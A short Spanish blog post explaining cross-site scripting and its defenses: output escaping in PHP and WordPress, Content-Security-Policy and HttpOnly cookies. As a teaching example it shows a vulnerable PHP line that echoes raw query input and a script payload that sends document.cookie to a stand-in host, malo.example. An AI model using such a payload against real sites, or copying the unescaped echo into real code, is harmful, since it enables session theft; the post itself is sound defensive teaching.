---
layout: post
title: "XSS: cuando tu web ejecuta el código de otro"
date: 2026-11-11 19:00:00 +0100
categoria: Seguridad
description: "Qué es el cross-site scripting, un ejemplo sencillo y cómo se evita escapando la salida."
---

El XSS (*cross-site scripting*) pasa cuando una web muestra texto de un usuario sin limpiarlo y el navegador lo interpreta como código.

## Un ejemplo

Una web de reseñas muestra el nombre del autor así:

```php
echo '<p>' . $_GET['nombre'] . '</p>';
```

Si alguien comparte un enlace con este nombre:

```
<script>fetch('https://malo.example/?c='+document.cookie)</script>
```

Quien abra el enlace ejecutará ese código **en tu web**, con su sesión iniciada.

## La regla: escapa al mostrar

No se trata de limpiar todo al guardar, sino de **escapar en el momento de mostrar**, según dónde va el texto:

```php
echo '<p>' . htmlspecialchars( $nombre, ENT_QUOTES, 'UTF-8' ) . '</p>';
```

En WordPress hay una función para cada sitio:

| Dónde va el texto | Función |
| --- | --- |
| Dentro de HTML | `esc_html()` |
| Dentro de un atributo | `esc_attr()` |
| En un enlace | `esc_url()` |
| HTML permitido (negritas, enlaces) | `wp_kses_post()` |

## Una segunda red: la política de seguridad de contenido

La cabecera `Content-Security-Policy` le dice al navegador de dónde puede cargar scripts. Esta misma web solo permite scripts de su propio dominio: aunque alguien colara un `<script>` en una página, el navegador no lo ejecutaría.

## Y las cookies de sesión

Márcalas con `HttpOnly` para que JavaScript no pueda leerlas. Así, si se cuela un XSS, no se lleva la sesión.
